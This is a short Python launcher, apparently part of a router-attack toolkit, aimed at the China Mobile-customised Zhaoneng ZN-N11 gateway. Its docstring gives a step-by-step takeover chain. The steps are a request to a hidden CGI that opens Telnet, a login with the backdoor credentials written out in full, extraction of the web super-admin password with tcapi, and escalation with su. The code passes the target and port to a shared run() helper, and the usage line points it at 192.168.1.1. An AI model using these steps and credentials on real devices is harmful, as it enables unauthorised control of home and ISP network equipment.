#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""兆能 ZN-N11（中国移动定制）

家族：兆能/吉比特，Boa + getGateHide.cgi（不是中兴 .gch）
默认端口：80（Telnet 固定 23）
用法：python3 models/zn_n11.py -H 192.168.1.1

流程（2026-12-03 真机验证）：
  1. GET /cgi-bin/getGateHide.cgi → Family GateWay，同时开启 Telnet
  2. Telnet CMCCAdmin / s2@We3%Dc#
  3. tcapi get Account_Entry0 web_passwd → Web 超管口令
  提权需手工 su cmccadmin（口令即 web_passwd）
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from models._base import run

if __name__ == "__main__":
    sys.exit(run("zhaoneng", 80))
